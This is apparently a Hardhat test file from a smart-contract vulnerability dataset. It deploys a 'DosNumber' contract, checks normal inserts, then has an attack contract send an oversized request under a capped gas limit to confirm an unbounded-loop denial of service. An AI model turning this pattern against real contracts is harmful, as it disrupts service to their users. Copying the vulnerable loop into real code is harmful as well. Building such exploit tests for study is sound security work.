const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("DosNumber denial_of_service", function () {
  const victimJsonPath = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/denial_of_service/dos_number.sol/DosNumber.json"
  );

  async function deployVictim() {
    const json = JSON.parse(fs.readFileSync(victimJsonPath));
    const F = await ethers.getContractFactory(json.abi, json.bytecode);
    const victim = await F.deploy();
    await victim.waitForDeployment();
    return victim;
  }

  it("functional check", async function () {
    const victim = await deployVictim();

    // Honest user inserts a modest number of elements, as intended.
    const tx = await victim.insertNnumbers(7, 100);
    await tx.wait();

    expect(await victim.getLengthArray()).to.equal(100n);
    expect(await victim.getRealLengthArray()).to.equal(100n);

    // A second honest insert keeps working and extends the logical length.
    const tx2 = await victim.insertNnumbers(9, 50);
    await tx2.wait();
    expect(await victim.getLengthArray()).to.equal(150n);
  });

  it("exploit", async function () {
    const victim = await deployVictim();

    const AttackF = await ethers.getContractFactory(
      "contracts/llm/dos_number_attack.sol:DosNumberAttack"
    );
    const attacker = await AttackF.deploy(await victim.getAddress());
    await attacker.waitForDeployment();

    // Cap the gas for the call to a value well below what the unbounded
    // loop would require for a large request. On the vulnerable contract
    // this out-of-gas condition makes the transaction revert: the function
    // cannot service a large (but otherwise legitimate) request => DoS.
    const bigCount = 100000;

    let reverted = false;
    try {
      const tx = await attacker.attack(bigCount, { gasLimit: 3000000 });
      await tx.wait();
    } catch (e) {
      reverted = true;
    }

    // Attack succeeded: the unbounded loop caused the transaction to fail.
    expect(reverted).to.equal(true);

    // And the victim's state confirms the operation did not complete.
    expect(await victim.getLengthArray()).to.be.lessThan(BigInt(bigCount));
  });
});
